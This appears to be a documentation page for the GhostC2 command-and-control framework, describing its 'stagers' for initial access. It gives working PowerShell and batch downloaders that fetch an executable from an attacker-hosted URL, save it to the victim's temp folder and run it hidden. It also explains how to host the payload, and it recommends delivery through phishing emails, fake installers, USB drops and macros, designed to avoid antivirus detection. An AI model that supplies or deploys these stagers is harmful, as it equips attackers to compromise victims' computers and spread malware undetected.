# 🎯 Stagers (Initial Access)

GhostC2 supports multiple stagers that act as lightweight downloaders to fetch and execute the full GhostC2 agent from a remote server.

These are ideal for phishing, dropper chains, macro loaders, and other initial access vectors.

All stagers are located in:

```
/stagers
```

---

## 🪖 PowerShell Stager (`payload_stager.ps1`)

This script downloads the GhostC2 `.exe` payload from a specified URL and silently runs it from the victim’s `%TEMP%` directory.

```powershell
$payloadUrl = "http://your.server.ip/builds/ghost_payload.exe"
$localPath = "$env:TEMP\\ghostsvc.exe"
Invoke-WebRequest -Uri $payloadUrl -OutFile $localPath -UseBasicParsing
Start-Process -FilePath $localPath -WindowStyle Hidden
```

### 🔸 Use Cases

- Word macros
- USB drops
- Shortcut chains
- Post-exploit execution

---

## 🧱 Batch Stager (`payload_stager.bat`)

A simple `.bat` script for legacy systems or phishing delivery.

```bat
@echo off
set PAYLOAD_URL=http://your.server.ip/builds/ghost_payload.exe
set PAYLOAD_PATH=%TEMP%\ghostsvc.exe

powershell -Command "Invoke-WebRequest -Uri '%PAYLOAD_URL%' -OutFile '%PAYLOAD_PATH%' -UseBasicParsing"
start "" "%PAYLOAD_PATH%"
```

### 🔸 Use Cases

- Attached to phishing emails as disguised `.zip`
- Dropped as fake installers
- Used with `.lnk` shortcut execution

---

## 📦 Hosting Payloads for Stagers

Make sure your payload is publicly accessible:

```bash
scp builds/ghost_payload.exe user@your.vps.ip:/var/www/html/builds/
```

Then reference it in your stagers:

```
http://your.vps.ip/builds/ghost_payload.exe
```

Or with a domain:

```
https://cdn.yourdomain.com/builds/ghost_payload.exe
```

---

## 📁 Stager Directory Structure

```
GhostC2/
├── stagers/
│   ├── payload_stager.ps1
│   └── payload_stager.bat
```

---

## 🔐 Reminder

Stagers do **not** contain the full agent code. They are small downloaders designed to minimize AV detection and allow modular delivery of new polymorphic payloads.

---

## ⏭ Next Steps

- [Persistence Techniques](./Persistence)
- [Operator Console](./Operator-Usage)
